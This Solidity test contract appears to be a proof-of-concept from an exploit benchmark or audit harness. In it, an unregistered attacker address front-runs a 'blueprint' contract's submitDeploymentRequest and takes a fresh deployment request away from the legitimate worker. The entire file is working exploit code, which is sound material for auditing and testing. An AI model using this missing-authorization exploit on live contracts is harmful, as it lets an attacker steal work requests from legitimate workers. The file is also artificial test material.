// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_149_L11_r1 is ExhibitHarness {
    address private constant USER = address(0xCAFE);
    address private constant ATTACKER = address(0xBEEF);

    function _createRequest(bytes32 seed) private returns (bytes32 projectId, bytes32 requestId) {
        projectId = keccak256(abi.encodePacked("proj", seed));
        vm.prank(USER);
        requestId = blueprint.createProjectIDAndDeploymentRequest(
            projectId,
            "proposal",
            "https://example.com"
        );
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        // Legitimate worker registers a public key.
        vm.prank(workerAddress);
        blueprint.setWorkerPublicKey(hex"1234");
        assertEq(blueprint.getWorkerPublicKey(ATTACKER).length, 0, "attacker should be unregistered");

        // Baseline: legitimate worker can claim a fresh public deployment request.
        (bytes32 p1, bytes32 r1) = _createRequest("pre");
        vm.prank(workerAddress);
        bool okBefore = _probe(
            "workerClaims",
            address(blueprint),
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", p1, r1)
        );
        assertTrue(okBefore, "legitimate worker could not claim before attack");

        // Attack: unregistered attacker claims a fresh request first.
        (bytes32 p2, bytes32 r2) = _createRequest("post");
        vm.prank(ATTACKER);
        bool claimed = blueprint.submitDeploymentRequest(p2, r2);
        assertTrue(claimed, "attacker claim failed");

        // Harm: legitimate worker can no longer claim the same fresh request.
        vm.prank(workerAddress);
        bool okAfter = _probe(
            "workerClaims",
            address(blueprint),
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", p2, r2)
        );
        assertFalse(okAfter, "legitimate worker still claimed after attacker");
    }
}
